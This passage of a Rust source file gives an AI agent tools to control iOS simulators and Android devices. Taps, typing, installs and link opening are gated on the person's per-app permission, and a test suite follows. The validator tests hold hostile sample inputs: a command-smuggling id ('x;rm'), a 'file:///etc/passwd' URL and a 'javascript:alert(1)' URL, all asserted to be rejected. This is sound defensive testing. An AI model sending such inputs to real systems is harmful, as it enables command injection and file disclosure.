        to: to.map(|p| Pt { x: p.0.round(), y: p.1.round() }),
        detail: detail.chars().take(MAX_TEXT).collect(),
    }
}

/// The input went through: the window shows it (`Act`).
/// Not once the turn ended (Stop while a call still ran: the badge must not
/// come back for a turn that is over), as `permit` asks nothing then.
/// ENDED stays held across the insert and the event: `end_turn` takes it
/// first, so either this call sees the end, or its `act` is out before
/// `end_turn` removes the session from ACTED and sends `done`.
fn acted(session: &str, w: &Who, action: &'static str, at: Option<(f64, f64)>, to: Option<(f64, f64)>, detail: &str) {
    let ended = ENDED.lock().unwrap();
    if ended.contains(session) {
        return;
    }
    ACTED.lock().unwrap().insert(session.to_string());
    if let Some(app) = APP.get() {
        let _ = app.emit_to("main", "agent-device", act_event(session, w, action, at, to, detail));
    }
    drop(ended);
}

/// The device the person picked in the Device panel (platform, id): the
/// agent's default.
static PICKED: LazyLock<Mutex<Option<(String, String)>>> = LazyLock::new(Default::default);

/// The panel's pick (`device_pick`); an id that can't be a device is ignored.
pub fn set_picked(platform: &str, id: &str) {
    if check(platform, id).is_ok() {
        *PICKED.lock().unwrap() = Some((platform.to_string(), id.to_string()));
    }
}

/// The device a call means among `all`: the one named by `id`, else the one
/// `picked` in the panel when it runs (and is of `platform` when one is
/// asked for), else the first running one.
fn choose<'a>(all: &'a [Device], id: Option<&str>, platform: Option<&str>, picked: Option<&(String, String)>) -> Option<&'a Device> {
    let fits = |d: &&Device| running(d) && platform.is_none_or(|p| d.platform == p);
    match id {
        Some(id) => all.iter().find(|d| d.id == id),
        None => picked
            .and_then(|(p, i)| all.iter().filter(fits).find(|d| d.platform == p && &d.id == i))
            .or_else(|| all.iter().find(fits)),
    }
}

/// The simulators and devices a call can reach (the AVDs not started left
/// out: `emulator -list-avds` on every input was the slow part),
/// of `platform` alone when it is given.
fn live(platform: Option<&str>) -> Vec<Device> {
    let mut out = if platform.is_none_or(|p| p == "ios") { ios_list() } else { vec![] };
    if platform.is_none_or(|p| p == "android") {
        if let Some(adb) = adb() {
            out.extend(run(Command::new(adb).args(["devices", "-l"]), CALL).map(|o| parse_adb_devices(&String::from_utf8_lossy(&o))).unwrap_or_default());
        }
    }
    out
}

/// The session is gone: its session-wide grants go too.
pub fn forget_session(session: &str) {
    SESSION_OK.lock().unwrap().remove(session);
    end_turn(session);
    ENDED.lock().unwrap().remove(session);
}

/// A turn of `session` starts (renviel_tools::register): its device calls
/// may ask again.
pub fn start_turn(session: &str) {
    ENDED.lock().unwrap().remove(session);
}

/// The device a call means: the one named, else the one picked in the
/// Device panel, else the first running one (`choose`).
fn target(args: &Value) -> Result<Device, String> {
    let id = args.get("id").and_then(Value::as_str);
    let platform = args.get("platform").and_then(Value::as_str);
    if id.is_some_and(|i| i.starts_with("avd:")) {
        return Err("device:not-running".into());
    }
    let all = live(platform);
    let picked = PICKED.lock().unwrap().clone();
    choose(&all, id, platform, picked.as_ref()).cloned().ok_or_else(|| "no running simulator or device: start one in Renviel's Device panel (or name one from device_list)".into())
}

/// Who a grant on `d` is for (`Who`); `avd` = the emulator's AVD name
/// (`avd_name`, "" when not one), shown in place of the model every Google
/// emulator image shares.
fn who(d: &Device, avd: &str) -> Who {
    let name = if avd.is_empty() { d.name.clone() } else { avd.replace('_', " ") };
    Who { platform: d.platform.to_string(), id: d.id.clone(), name, instance: format!("{}\u{1f}{avd}", d.conn), via: via(d, avd) }
}

/// How `d` is connected, for the question: an iOS simulator, an Android
/// emulator (`emulator-<port>`, or one whose AVD is known), a device over
/// the network (`adb connect`'s `host:port`, wireless debugging's
/// `adb-…._adb-tls-connect._tcp`), else one on USB.
fn via(d: &Device, avd: &str) -> &'static str {
    if d.platform == "ios" {
        "simulator"
    } else if !avd.is_empty() || d.id.starts_with("emulator-") {
        "emulator"
    } else if d.id.contains(':') || d.id.contains("._adb-tls") {
        "network"
    } else {
        "usb"
    }
}

/// Who a grant on `d` is for, its AVD read when it is an emulator.
fn device_who(d: &Device) -> Who {
    let avd = if d.platform == "android" { avd_name(&d.id) } else { String::new() };
    who(d, &avd)
}

/// `d`, once the person allowed each of `needs` on it, and who it is.
fn permit_on(session: &str, d: Device, needs: &[Need]) -> Result<(Device, Who), String> {
    let w = device_who(&d);
    for need in needs {
        permit(session, &w, need)?;
    }
    Ok((d, w))
}

/// The device an acting call means, once the person allowed `need` on it.
fn acting_target(session: &str, args: &Value, need: &Need) -> Result<(Device, Who), String> {
    permit_on(session, ready(target(args)?, false)?, std::slice::from_ref(need))
}

/// device → its lock: the agent's taps, swipes and texts on one device take
/// turns from reading the app in front to the input (`act_in_front`)
static HELD: LazyLock<Mutex<HashMap<String, Arc<Mutex<()>>>>> = LazyLock::new(Default::default);

fn hold(w: &Who) -> Arc<Mutex<()>> {
    HELD.lock().unwrap().entry(format!("{}\u{1f}{}", w.platform, w.id)).or_default().clone()
}

/// One tap, swipe or text on the device `w`, done only where the person
/// allowed it. With the device held (parallel calls on it take turns), the
/// apps in front are read (`read`) and, when all they need (`needs_of`) is
/// allowed, the input goes at once. Otherwise the device is let go, the
/// person is asked (`ask`, which can take 50 s), and the apps in front are
/// read again, held, right before the input, which goes only when all they
/// now need is already allowed (the app was read once, before the
/// question, and a text allowed for the home screen went into the browser
/// that came forward while the person answered).
fn act_in_front(
    session: &str,
    w: &Who,
    read: &dyn Fn() -> Seen,
    needs_of: &dyn Fn(Seen) -> Vec<Need>,
    ask: &dyn Fn(&Need) -> Result<(), String>,
    act: &dyn Fn() -> Result<(), String>,
) -> Result<(), String> {
    let all_allowed = |needs: &[Need]| needs.iter().all(|n| allowed(session, &grant_keys(w, n)));
    let device = hold(w);
    let needs = {
        let _held = device.lock().unwrap_or_else(|e| e.into_inner());
        let needs = needs_of(read());
        if all_allowed(&needs) {
            return act();
        }
        needs
    };
    for need in &needs {
        ask(need)?;
    }
    let _held = device.lock().unwrap_or_else(|e| e.into_inner());
    if !all_allowed(&needs_of(read())) {
        return Err(format!(
            "the app in front on {} changed while the person was being asked, so nothing was done; take a new screenshot and try again",
            crate::computer_use::clean(&w.name, 60)
        ));
    }
    act()
}

/// The grant key's app for a window Renviel can't name over `under`
/// (`Front::Over`): "?" and the apps, which no app id can be, so an answer
/// about it covers that state over those apps only; "" = nothing named.
fn over_key(under: &[String]) -> String {
    if under.is_empty() {
        String::new()
    } else {
        format!("?{}", under.join(" "))
    }
}

/// What a tap or swipe needs, by the apps in front: each one's OK
/// (`Need::App`), and for each one in `SENDING_APPS` or a home screen (its
/// keyboard types text, a tap pastes, sends or follows a link) that app's
/// for this turn (`Need::Touch`) in its place (a home screen next
/// to another app, as while an app started from it comes forward, asked
/// about the home screen only, and the other app was never asked about).
/// When Renviel can't tell which app is in front: the app in
/// `SENDING_APPS` among those under a window it can't name, else that
/// window over those apps (`over_key`), for this turn.
fn touch_needs(seen: impl Into<Seen>) -> Vec<Need> {
    let seen = seen.into();
    match seen.front.clone() {
        Front::Apps(apps) if !apps.is_empty() => apps.into_iter().map(|a| if sends_out(&a) || seen.home(&a) { Need::Touch(a) } else { Need::App(a) }).collect(),
        Front::Over(under) => vec![Need::Touch(under.iter().find(|a| sends_out(a)).cloned().unwrap_or_else(|| over_key(&under)))],
        _ => vec![Need::Touch(String::new())],
    }
}

/// What typing `text` needs, by the apps in front: each one's OK, and
/// for each one in `SENDING_APPS` or a home screen, that very text into it
/// in its place; into a window Renviel can't name, that very text.
fn type_needs(seen: impl Into<Seen>, text: &str) -> Vec<Need> {
    let seen = seen.into();
    let ty = |app: String| vec![Need::Type { app, text: text.to_string() }];
    match seen.front.clone() {
        Front::Apps(apps) if !apps.is_empty() => apps.into_iter().map(|a| if sends_out(&a) || seen.home(&a) { Need::Type { app: a, text: text.to_string() } } else { Need::App(a) }).collect(),
        Front::Over(under) => ty(under.iter().find(|a| sends_out(a)).cloned().unwrap_or_else(|| over_key(&under))),
        _ => ty(String::new()),
    }
}

/// What starting `app` needs: that app's OK, the same one that covers acting
/// in it (`Need::App`), or, for an app in `SENDING_APPS`, one of its own.
fn launch_need(app: &str) -> Need {
    if sends_out(app) {
        Need::Launch(app.to_string())
    } else {
        Need::App(app.to_string())
    }
}

/// a simulator that has booted or a device adb can talk to (not one shut
/// down, an AVD not started, a phone `unauthorized` or `offline`)
fn running(d: &Device) -> bool {
    d.state == "booted" || d.state == "device"
}

/// `d`, refused before anyone is asked when it can't do what the call does
/// (such a question could never lead to an
/// action): when it isn't running, and for a tap, swipe or text (`input`)
/// when it can't take one (an iOS simulator without idb).
fn ready(d: Device, input: bool) -> Result<Device, String> {
    if !running(&d) {
        return Err("device:not-running".into());
    }
    if input && !d.touch {
        return Err(if d.platform == "ios" { "device:no-idb" } else { "device:not-running" }.into());
    }
    Ok(d)
}

/// The device a tap, swipe or text means, when it can take one.
fn touch_target(args: &Value) -> Result<Device, String> {
    ready(target(args)?, true)
}

fn str_arg<'a>(args: &'a Value, k: &str) -> Result<&'a str, String> {
    args.get(k).and_then(Value::as_str).ok_or_else(|| format!("{k} is required"))
}

fn num(args: &Value, k: &str) -> Result<f64, String> {
    args.get(k).and_then(Value::as_f64).filter(|v| v.is_finite() && *v >= 0.0).ok_or_else(|| format!("{k} is required"))
}

/// A device as a tool's result names it, `Pixel 9 (android emulator-5554)`:
/// the chat's row reads the name back from it (lib/tool-label.ts
/// `deviceOfResult`), so a call that named no device still says which one.
fn device_named(name: &str, platform: &str, id: &str) -> String {
    format!("{} ({platform} {id})", crate::computer_use::clean(name, 60))
}

/// An input's result: what was done and on which device (`device_named`).
fn done_on(what: &str, w: &Who) -> String {
    format!("{what} on {}", device_named(&w.name, &w.platform, &w.id))
}

/// One tool call → MCP content blocks. Looking needs only the setting;
/// acting needs the person's OK (`permit`): for each app started or acted in
/// (`front` reads which app is in front before every tap, swipe and text),
/// for each site a link opens, for each package installed; in an app of
/// `SENDING_APPS`, taps for the turn and each text typed.
pub fn agent_call(session: &str, name: &str, args: &Value, read_only: bool) -> Result<Vec<Value>, String> {
    let text = |t: String| vec![json!({"type": "text", "text": t})];
    if read_only && !matches!(name, "device_list" | "device_screenshot") {
        return Err("this turn is read-only: the device can be looked at, not used".into());
    }
    // a point of the agent's picture (`agent_picture`) on `d`'s screen
    let at = |d: &Device, x: &str, y: &str, clamp: bool| -> Result<(f64, f64), String> {
        let p = (num(args, x)?, num(args, y)?);
        let full = screen_size(d.platform, &d.id).unwrap_or((0, 0));
        to_screen(full, given_size(d.platform, &d.id, full), p, clamp)
    };
    match name {
        "device_list" => {
            let all = list();
            let picked = PICKED.lock().unwrap().clone();
            let mut out = serde_json::to_string_pretty(&all).unwrap_or_default();
            if let Some(d) = choose(&all, None, None, picked.as_ref()) {
                out.push_str(&format!("\n\nWithout an id the tools use {} ({} {}).", crate::computer_use::clean(&d.name, 60), d.platform, d.id));
            }
            Ok(text(out))
        }
        "device_screenshot" => {
            use base64::Engine;
            let d = target(args)?;
            let (p, id) = (d.platform, d.id.clone());
            let png = screenshot(p, &id)?;
            let (w, h) = png_size(&png).unwrap_or((0, 0));
            let (pic, (pw, ph)) = agent_picture(&png);
            // the taps that follow are read in this picture, whatever its size
            GIVEN.lock().unwrap().insert(format!("{p}\u{1f}{id}"), ((w, h), (pw, ph)));
            let named = device_named(&d.name, p, &id);
            let said = if (pw, ph) == (w, h) {
                format!("{named}: {w}×{h} pixels. Give device_tap, device_long_press and device_swipe points in this picture's pixels.")
            } else {
                format!(
                    "{named}: a picture of {pw}×{ph} pixels, the {w}×{h} screen scaled by {:.3}. Give device_tap, device_long_press and device_swipe points in this picture's pixels; Renviel scales them back to the screen.",
                    pw as f64 / w as f64
                )
            };
            Ok(vec![json!({"type": "image", "data": base64::engine::general_purpose::STANDARD.encode(&pic), "mimeType": "image/png"}), json!({"type": "text", "text": said})])
        }
        "device_tap" => {
            let d = touch_target(args)?;
            let (x, y) = at(&d, "x", "y", false)?;
            let w = device_who(&d);
            act_in_front(session, &w, &|| front(&d), &|f| touch_needs(f), &|n| permit(session, &w, n), &|| tap(d.platform, &d.id, x, y))?;
            acted(session, &w, "tap", Some((x, y)), None, "");
            Ok(text(done_on("tapped", &w)))
        }
        "device_long_press" => {
            let d = touch_target(args)?;
            let (x, y) = at(&d, "x", "y", false)?;
            let ms = args.get("ms").and_then(Value::as_f64).filter(|v| v.is_finite()).map_or(800, |v| v.clamp(300.0, 3000.0) as u32);
            let w = device_who(&d);
            act_in_front(session, &w, &|| front(&d), &|f| touch_needs(f), &|n| permit(session, &w, n), &|| long_press(d.platform, &d.id, x, y, ms))?;
            acted(session, &w, "long_press", Some((x, y)), None, "");
            Ok(text(done_on("pressed and held", &w)))
        }
        "device_swipe" => {
            let d = touch_target(args)?;
            let (from, to) = (at(&d, "x1", "y1", true)?, at(&d, "x2", "y2", true)?);
            let w = device_who(&d);
            act_in_front(session, &w, &|| front(&d), &|f| touch_needs(f), &|n| permit(session, &w, n), &|| swipe(d.platform, &d.id, from, to, 300))?;
            acted(session, &w, "swipe", Some(from), Some(to), "");
            Ok(text(done_on("swiped", &w)))
        }
        "device_key" => {
            let k = str_arg(args, "key")?;
            if !KEYS.contains(&k) {
                return Err(format!("key must be one of {}", KEYS.join(", ")));
            }
            let d = touch_target(args)?;
            // a key the device hasn't asks nobody
            if key_args(d.platform, k).is_err() {
                return Err(format!("an iOS simulator has no {k} key: tap the app's own button instead"));
            }
            let w = device_who(&d);
            act_in_front(session, &w, &|| front(&d), &|f| touch_needs(f), &|n| permit(session, &w, n), &|| key(d.platform, &d.id, k))?;
            acted(session, &w, "key", None, None, k);
            Ok(text(done_on(&format!("pressed {k}"), &w)))
        }
        "device_type" => {
            let raw = str_arg(args, "text")?;
            // a line break or a tab would be dropped and the rest reported
            // typed: refused, asks nobody
            if raw.chars().any(char::is_control) {
                return Err(
                    "the text has a line break, a tab or another control character, which can't be typed, so nothing was typed. \
                     Type each line on its own and press Enter with device_key"
                        .into(),
                );
            }
            // nor cut short at MAX_TEXT (asks nobody)
            if too_long(raw) {
                return Err(format!(
                    "the text is longer than {MAX_TEXT} characters, so nothing was typed. Type it in parts of at most {MAX_TEXT}"
                ));
            }
            // what is asked about is what is typed
            let t = typed(raw);
            if t.is_empty() {
                return Ok(text("typed".into()));
            }
            let d = touch_target(args)?;
            // never reported typed while characters are lost (asks nobody)
            if d.platform == "android" && !android_types(&t) {
                return Err(
                    "Android's input types ASCII only, and this text has other characters (like ğ, ş, ı, é or an emoji), so nothing was typed. \
                     Type ASCII text, or ask the person to type the rest"
                        .into(),
                );
            }
            if d.platform == "android" && !android_keeps(&t) {
                return Err(
                    "Android's input reads %s as a space, so text containing %s can't be typed as it is, and nothing was typed. \
                     Type the parts around it, or ask the person to type it"
                        .into(),
                );
            }
            let w = device_who(&d);
            act_in_front(session, &w, &|| front(&d), &|f| type_needs(f, &t), &|n| permit(session, &w, n), &|| self::text(d.platform, &d.id, &t))?;
            acted(session, &w, "type", None, None, &t);
            Ok(text(done_on("typed", &w)))
        }
        "device_install" => {
            let path = str_arg(args, "path")?;
            // no path a computer has: refused before it reaches the question
            if path.len() > 4096 {
                return Err("device:package".into());
            }
            // a package that can't be installed asks nobody
            // (a relative path, an .aab, an .ipa or a build not
            // there yet was asked about, then refused after the answer)
            let d = ready(target(args)?, false)?;
            if !package_ok(d.platform, Path::new(path)) {
                return Err("device:package".into());
            }
            let (d, w) = permit_on(session, d, &[Need::Install(path.to_string())])?;
            install(d.platform, &d.id, Path::new(path))?;
            Ok(text(done_on("installed", &w)))
        }
        "device_launch" => {
            let app = str_arg(args, "app")?;
            // an id the device would refuse asks nobody
            if !plain(app) {
                return Err("device:app".into());
            }
            let (d, w) = acting_target(session, args, &launch_need(app))?;
            launch(d.platform, &d.id, app)?;
            acted(session, &w, "launch", None, None, app);
            Ok(text(done_on("launched", &w)))
        }
        "device_open_url" => {
            // a link the device would refuse asks nobody; the one form of it
            // is checked, asked about and opened (`\` read as `/`
            // by the site check and not by simctl let another host through)
            let url = device_link(str_arg(args, "url")?).ok_or("device:url")?;
            let need = Need::Open { site: link_site(&url), url: url.clone() };
            let (d, w) = acting_target(session, args, &need)?;
            open_url(d.platform, &d.id, &url)?;
            acted(session, &w, "open", None, None, &act_link(&url));
            Ok(text(done_on("opened", &w)))
        }
        _ => Err(format!("unknown tool: {name}")),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn simulators_are_read_from_simctl_json() {
        let json = r#"{"devices":{"com.apple.CoreSimulator.SimRuntime.iOS-26-5":[
            {"udid":"A1B2-C3","name":"iPhone 17","state":"Shutdown","isAvailable":true},
            {"udid":"D4E5-F6","name":"iPhone 17 Pro","state":"Booted","isAvailable":true},
            {"udid":"-bad","name":"x","state":"Booted","isAvailable":true},
            {"udid":"G7","name":"gone","state":"Shutdown","isAvailable":false}]}}"#;
        let d = parse_simctl(json, false);
        assert_eq!(d.iter().map(|x| (x.name.as_str(), x.state.as_str())).collect::<Vec<_>>(), [("iPhone 17 Pro", "booted"), ("iPhone 17", "shutdown")]);
        assert_eq!(d[0].detail, "iOS 26.5");
    }

    #[test]
    fn adb_devices_are_read() {
        let out = "* daemon started successfully\nList of devices attached\nemulator-5554          device product:sdk_gphone64_arm64 model:sdk_gphone64_arm64 device:emu64a transport_id:1\nR58M123  unauthorized usb:1-1 transport_id:2\n\n";
        let d = parse_adb_devices(out);
        assert_eq!(d.len(), 2);
        assert_eq!((d[0].id.as_str(), d[0].name.as_str(), d[0].touch), ("emulator-5554", "sdk gphone64 arm64", true));
        assert_eq!((d[1].state.as_str(), d[1].touch), ("unauthorized", false));
        // the connection each grant is keyed on, never sent to the window
        assert_eq!((d[0].conn.as_str(), d[1].conn.as_str()), ("1", "2"));
        assert!(!serde_json::to_string(&d[0]).unwrap().contains("conn"));
        assert_eq!(first_avd_line("Pixel_9_API_35\r\nOK\r\n"), "Pixel_9_API_35");
        assert_eq!(first_avd_line("OK\r\n"), "");
        assert_eq!(first_avd_line(""), "");
    }

    #[test]
    fn what_reaches_a_command_is_checked() {
        assert!(plain("com.example.app") && plain("emulator-5554") && plain("8F2A-11"));
        for bad in ["-s", "a b", "a;b", "", "../x"] {
            assert!(!plain(bad), "{bad}");
        }
        assert!(check("ios", "x;rm").is_err() && check("windows", "x").is_err());
        assert_eq!(android_text_arg("it's a test"), "'it'\\''s%sa%stest'");
        assert!(plain_url("myapp://open/42") && plain_url("https://example.com/a?b=1"));
        for bad in ["file:///etc/passwd", "javascript:alert(1)", "https://a b", "noscheme", "x:'y'"] {
            assert!(!plain_url(bad), "{bad}");
        }
        assert!(install("android", "emulator-5554", Path::new("relative.apk")).is_err());
    }

    /// A package that can't be installed, or a device that can't do what a
    /// call does, is refused before anyone is asked
    /// (a relative path, an .aab or a missing build raised
    /// "Install an app on Pixel 9?" and failed after the answer; a tap on a
    /// phone `unauthorized` or a simulator shut down asked "can't tell which
    /// app is in front" first).
    #[test]
    fn what_can_never_happen_asks_nobody() {
        let dir = std::env::temp_dir().join(format!("renviel-dev-pkg-{}", std::process::id()));
        std::fs::create_dir_all(dir.join("App.app")).unwrap();
        std::fs::create_dir_all(dir.join("folder.apk")).unwrap();
        for f in ["app-debug.apk", "app-release.aab", "App.ipa", "APP.APK"] {
            std::fs::write(dir.join(f), b"x").unwrap();
        }
        assert!(package_ok("android", &dir.join("app-debug.apk")));
        assert!(package_ok("android", &dir.join("APP.APK")));
        assert!(package_ok("ios", &dir.join("App.app")));
        for (platform, bad) in [
            ("android", dir.join("app-release.aab")),
            ("android", dir.join("not-built-yet.apk")),
            ("android", dir.join("folder.apk")),
            ("android", PathBuf::from("app/build/outputs/apk/debug/app-debug.apk")),
            ("ios", dir.join("App.ipa")),
            ("ios", dir.join("app-debug.apk")),
            ("ios", PathBuf::from("App.app")),
        ] {
            assert!(!package_ok(platform, &bad), "{platform} {bad:?}");
        }
        let _ = std::fs::remove_dir_all(&dir);
        let dev = |platform: &'static str, state: &str, touch: bool| Device { platform, id: "x".into(), name: "x".into(), state: state.into(), detail: String::new(), touch, conn: String::new() };
        assert!(ready(dev("android", "device", true), true).is_ok());
        assert!(ready(dev("ios", "booted", true), true).is_ok());
        assert!(ready(dev("ios", "booted", false), false).is_ok(), "install, launch and links need no idb");
        assert_eq!(ready(dev("ios", "booted", false), true).unwrap_err(), "device:no-idb");
        for (platform, state) in [("android", "unauthorized"), ("android", "offline"), ("android", "avd"), ("ios", "shutdown"), ("ios", "booting")] {
            for input in [true, false] {
                assert_eq!(ready(dev(platform, state, false), input).unwrap_err(), "device:not-running", "{platform} {state}");
            }
        }
    }

    #[test]
    fn a_png_tells_its_size() {
        let mut png = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".to_vec();
        png.extend_from_slice(&1206u32.to_be_bytes());
        png.extend_from_slice(&2622u32.to_be_bytes());
        assert_eq!(png_size(&png), Some((1206, 2622)));
        assert_eq!(png_size(b"nope"), None);
    }

    /// By the width alone a landscape iPhone read
    /// 2x, and taps landed 1.5x off
    #[test]
    fn an_ios_scale_reads_the_same_turned_sideways() {
        for (w, h, s) in [(1206, 2622, 3.0), (1290, 2796, 3.0), (1080, 2340, 3.0), (750, 1334, 2.0), (828, 1792, 2.0), (1640, 2360, 2.0), (2064, 2752, 2.0)] {
            assert_eq!(ios_scale(w, h), s, "{w}x{h}");
            assert_eq!(ios_scale(h, w), s, "{h}x{w} (landscape)");
        }
    }

    fn png_of(w: u32, h: u32) -> Vec<u8> {
        let mut out = Vec::new();
        let mut enc = png::Encoder::new(&mut out, w, h);
        enc.set_color(png::ColorType::Rgb);
        enc.set_depth(png::BitDepth::Eight);
        let px: Vec<u8> = (0..w * h).flat_map(|i| [(i % 251) as u8, 40, 200]).collect();
        enc.write_header().unwrap().write_image_data(&px).unwrap();
        out
    }

    /// The agent's picture is at most 1280 px on
    /// its long side, says its scale, and taps in it reach the same spot
    #[test]
    fn the_agents_picture_is_scaled_down_and_its_taps_scaled_back() {
        assert_eq!(agent_size(1206, 2622), (588, 1278));
        assert_eq!(agent_size(2622, 1206), (1280, 588));
        assert_eq!(agent_size(1080, 1280), (1080, 1280));
        assert_eq!(agent_size(720, 1280), (720, 1280));
        // a real PNG: decoded, scaled, encoded again at that size
        let (pic, size) = agent_picture(&png_of(1206, 2622));
        assert_eq!(size, (588, 1278));
        assert_eq!(png_size(&pic), Some((588, 1278)));
        // small enough: the screenshot itself
        let small = png_of(400, 800);
        assert_eq!(agent_picture(&small), (small.clone(), (400, 800)));
        // something that isn't a PNG passes through
        assert_eq!(agent_picture(b"nope").1, (0, 0));
        // the picture's middle is the screen's middle; its corner the screen's
        let full = (1206, 2622);
        let pic = agent_size(1206, 2622);
        let (x, y) = to_screen(full, pic, (294.0, 639.0), false).unwrap();
        assert!((x - 603.0).abs() < 1.5 && (y - 1311.0).abs() < 1.5, "{x},{y}");
        assert_eq!(to_screen(full, pic, (588.0, 1278.0), false).unwrap(), (1205.0, 2621.0));
        // past the picture: a tap is refused, a swipe's end goes to the edge
        let e = to_screen(full, pic, (600.0, 10.0), false).unwrap_err();
        assert!(e.contains("outside the screen") && e.contains("588×1278"), "{e}");
        assert_eq!(to_screen(full, pic, (900.0, 10.0), true).unwrap().0, 1205.0);
        // a screen not read yet: the point as given
        assert_eq!(to_screen((0, 0), (0, 0), (5.0, 6.0), false).unwrap(), (5.0, 6.0));
        // unscaled screens keep their pixels
        assert_eq!(to_screen((720, 1280), (720, 1280), (100.0, 200.0), false).unwrap(), (100.0, 200.0));
    }

    /// A picture that couldn't be scaled went out at full size while
    /// the taps were still read as if scaled (2x off on an iPhone); the
    /// points are read in the picture the agent was really given
    #[test]
    fn taps_are_read_in_the_picture_the_agent_was_given() {
        let id = "given-test-1";
        // nothing given yet: the scaled size
        assert_eq!(given_size("android", id, (1206, 2622)), (588, 1278));
        // a full-size picture was given (scaling failed): read at full size
        GIVEN.lock().unwrap().insert(format!("android\u{1f}{id}"), ((1206, 2622), (1206, 2622)));
        let pic = given_size("android", id, (1206, 2622));
        assert_eq!(pic, (1206, 2622));
        assert_eq!(to_screen((1206, 2622), pic, (603.0, 1311.0), false).unwrap(), (603.0, 1311.0));
        assert!(to_screen((1206, 2622), pic, (1000.0, 2000.0), false).is_ok());
        // the screen changed size since (rotated): the given picture no longer applies
        assert_eq!(given_size("android", id, (2622, 1206)), (1280, 588));
        GIVEN.lock().unwrap().remove(&format!("android\u{1f}{id}"));
    }

    /// Control characters and Android's
    /// `%s` were dropped or turned into a space while "typed" came back
    #[test]
    fn text_that_would_change_on_the_way_is_refused() {
        assert!(android_keeps("100% sale") && !android_keeps("100%sale"));
        assert_eq!(text("android", "emulator-5554", "100%sale").unwrap_err(), "device:percent");
        for t in ["line1\nline2", "a\tb", "x\r"] {
            let e = agent_call("s-ctl", "device_type", &json!({"platform": "android", "text": t}), false).unwrap_err();
            assert!(e.contains("line break") && e.contains("device_key"), "{e}");
        }
    }

    /// The caption once named every Play Store link "market://details"
    #[test]
    fn the_caption_keeps_a_deep_link_whole() {
        assert_eq!(act_link("https://example.com/a?b=c"), "https://example.com");
        assert_eq!(act_link("HTTP://Example.com:8080/x"), "http://example.com:8080");
        assert_eq!(act_link("market://details?id=com.x"), "market://details?id=com.x");
        assert_eq!(act_link("fb://profile/123"), "fb://profile/123");
    }

    /// Text over MAX_TEXT was cut at 500 and reported typed: refused whole now
    #[test]
    fn text_over_the_limit_is_refused_whole() {
        let long = "x".repeat(MAX_TEXT + 1);
        assert!(too_long(&long) && !too_long(&"x".repeat(MAX_TEXT)));
        // characters, not bytes: 500 ğ fit
        assert!(!too_long(&"ğ".repeat(MAX_TEXT)));
        let e = agent_call("s-long", "device_type", &json!({"platform": "android", "text": long}), false).unwrap_err();
        assert!(e.contains("longer than 500") && e.contains("nothing was typed") && e.contains("in parts"), "{e}");
        assert_eq!(text("android", "emulator-5554", &long).unwrap_err(), "device:long");
        if cfg!(target_os = "macos") {
            assert_eq!(text("ios", "00008030-001A2B3C4D5E802E", &long).unwrap_err(), "device:long");
        }
    }

    /// a tool's result names the device, so the chat's row can (a call
    /// without an id gets the panel's pick)
    #[test]
    fn results_name_the_device() {
        assert_eq!(done_on("tapped", &pixel()), "tapped on Pixel 9 (android emulator-5554)");
        // a name from the device can't break the line the row reads
        assert_eq!(device_named("iPhone\n17", "ios", "A1-B2"), "iPhone 17 (ios A1-B2)");
        let src = include_str!("devices.rs");
        let body = &src[src.find("pub fn agent_call(").unwrap()..src.find("#[cfg(test)]\nmod tests").unwrap()];
        for tool in ["device_tap", "device_long_press", "device_swipe", "device_key", "device_type", "device_install", "device_launch", "device_open_url"] {
            let arm = &body[body.find(&format!("\"{tool}\" => {{")).unwrap()..];
            let arm = &arm[..arm.find("\n        }\n").unwrap()];
            assert!(arm.contains("Ok(text(done_on("), "{tool}");
        }
    }

    /// Android's `input text` drops or mangles
    /// non-ASCII text and still says it typed it
    #[test]
    fn android_refuses_text_it_cant_type() {
        assert!(android_types("hello, world! 42 #$%&*()"));
        for t in ["ğüşıöç", "İstanbul", "café", "naïve", "日本", "👍"] {
            assert!(!android_types(t), "{t}");
            assert_eq!(text("android", "emulator-5554", t).unwrap_err(), "device:ascii", "{t}");
        }
    }

    /// Keys and a long press
    #[test]
    fn keys_are_the_devices_own() {
        assert_eq!(key_args("android", "back").unwrap(), ["shell", "input", "keyevent", "4"]);
        assert_eq!(key_args("android", "home").unwrap(), ["shell", "input", "keyevent", "3"]);
        assert_eq!(key_args("android", "enter").unwrap(), ["shell", "input", "keyevent", "66"]);
        assert_eq!(key_args("android", "delete").unwrap(), ["shell", "input", "keyevent", "67"]);
        assert_eq!(key_args("android", "app_switch").unwrap(), ["shell", "input", "keyevent", "187"]);
        assert_eq!(key_args("ios", "home").unwrap(), ["ui", "button", "HOME"]);
        assert_eq!(key_args("ios", "enter").unwrap(), ["ui", "key", "40"]);
        assert_eq!(key_args("ios", "delete").unwrap(), ["ui", "key", "42"]);
        assert_eq!(key_args("ios", "back").unwrap_err(), "device:no-key");
        assert_eq!(key_args("ios", "app_switch").unwrap_err(), "device:no-key");
        assert_eq!(key_args("android", "power").unwrap_err(), "device:key");
        for k in KEYS {
            assert!(key_args("android", k).is_ok(), "{k}");
        }
        // the agent's tools offer them, with the long press, asked like a tap
        let tools = agent_tools(false);
        let names: Vec<&str> = tools.iter().filter_map(|t| t["name"].as_str()).collect();
        assert!(names.contains(&"device_key") && names.contains(&"device_long_press"), "{names:?}");
        let ro = agent_tools(true);
        assert!(!ro.iter().any(|t| matches!(t["name"].as_str(), Some("device_key" | "device_long_press"))));
        for n in ["device_key", "device_long_press"] {
            assert!(agent_call("s-ro-keys", n, &json!({"key": "back", "x": 1, "y": 1}), true).unwrap_err().contains("read-only"), "{n}");
        }
        let e = agent_call("s-keys", "device_key", &json!({"key": "power"}), false).unwrap_err();
        assert!(e.contains("back, home, enter, delete, app_switch"), "{e}");
        // the source: a key and a long press go through `act_in_front` with
        // `touch_needs`, like a tap (the person's OK for the app in front)
        let src = include_str!("devices.rs");
        for tool in ["\"device_key\" => {", "\"device_long_press\" => {"] {
            let body = &src[src.find(tool).unwrap()..];
            let body = &body[..body.find("Ok(text(").unwrap()];
            assert!(body.contains("act_in_front(session, &w, &|| front(&d), &|f| touch_needs(f)"), "{tool}");
        }
    }

    /// The device the person picked in the panel is
    /// the agent's default, when it runs
    #[test]
    fn the_panels_pick_is_the_default() {
        let dev = |platform: &'static str, id: &str, state: &str| Device { platform, id: id.into(), name: id.into(), state: state.into(), detail: String::new(), touch: true, conn: String::new() };
        let all = vec![dev("ios", "SIM-A", "booted"), dev("ios", "SIM-B", "shutdown"), dev("android", "emulator-5554", "device"), dev("android", "emulator-5556", "device")];
        let pick = |p: &str, i: &str| Some((p.to_string(), i.to_string()));
